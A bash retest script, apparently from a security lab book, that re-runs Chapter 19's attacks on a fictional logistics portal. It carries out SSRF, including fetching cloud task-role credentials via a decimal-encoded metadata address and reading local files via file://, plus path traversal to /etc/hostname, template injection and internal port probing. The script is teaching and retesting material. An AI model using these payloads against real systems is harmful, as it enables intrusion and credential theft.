#!/bin/bash
# retest.sh: tries the attack behind each of Chapter 19's findings
# again and says whether it still works. Run it from corvane-lab/lab
# on your computer:
#   ../scripts/ch19/retest.sh
# It signs in as Ben, Bea and the support test account, and leaves
# Company B's webhook pointing at your test site's /hook, verified.
# LAB ONLY.
K() { docker exec -w /root/ch19 kali bash -c "$1"; }
P=https://portal.corvane.example
report() {  # report ID "what" OPEN|FIXED "evidence"
  printf '%-4s %-34s %-6s %s\n' "$1" "$2" "$3" "${4:0:34}"; }
K "curl -s -o /dev/null -c ben.jar --json @ben.json $P/api/login
   curl -s -o /dev/null -c bea.jar --json @bea.json $P/api/login
   ./oidc-signin.py support.json >/dev/null"
last() { tail -1 | tr -d '\n'; }

# F44: server-side request forgery in the webhook check
r=$(K "./ssrf.sh http://rates.corvane.internal/" | last)
case "$r" in *"rate card"*) s=OPEN ;; *) s=FIXED ;; esac
report F44a "SSRF: internal service by name" $s "$r"
r=$(K "./ssrf.sh 'file:///etc/hostname#'" | last)
case "$r" in *portal-app*) s=OPEN ;; *) s=FIXED ;; esac
report F44b "SSRF: local file (file://)" $s "$r"
r=$(K "./ssrf.sh 'https://tester.lab.test/r?to=http://10.10.71.40/'" |
    last)
case "$r" in *"rate card"*) s=OPEN ;; *) s=FIXED ;; esac
report F44c "SSRF: through a redirect" $s "$r"
r=""
for id in eca8cfdd-e286-4682-a88a-b94251294311 \
          589185e1-b0ac-4cd3-8aa6-ce73e9826fc0; do
  for try in 1 2 3; do
    out=$(K "./ssrf.sh http://2852039170/v2/credentials/$id" | last)
    case "$out" in *AccessKeyId*) r="role credentials"; break 2 ;; esac
    r=$out
  done
done
[ "$r" = "role credentials" ] && s=OPEN || s=FIXED
report F44d "SSRF: task role credentials" $s "$r"

# F45: path traversal in proof-of-delivery documents
r=$(K "curl -s -b ben.jar -G $P/api/shipments/CVN-2612-06316/pod \
  --data-urlencode name=../../../etc/hostname")
case "$r" in portal-app*) s=OPEN ;; *) s=FIXED ;; esac
report F45 "path traversal, POD documents" $s "$r"

# F46: template injection in notification emails
r=$(K "curl -s -b bea.jar --json '{\"delayed\": \"{{ 7*7 }}\"}' \
  $P/api/company/notifications/preview | jq -r '.preview // .error'")
[ "$r" = 49 ] && s=OPEN || s=FIXED
report F46 "template injection, emails" $s "$r"

# F47: the carrier check reaches Corvane's own networks
r=$(K "./check.sh 10.10.72.30 3306")
[ "$r" = open ] && s=OPEN || s=FIXED
report F47 "carrier check probes inside" $s "$r"

# Put the webhook back where it belongs.
K "./ssrf.sh https://tester.lab.test/hook" >/dev/null
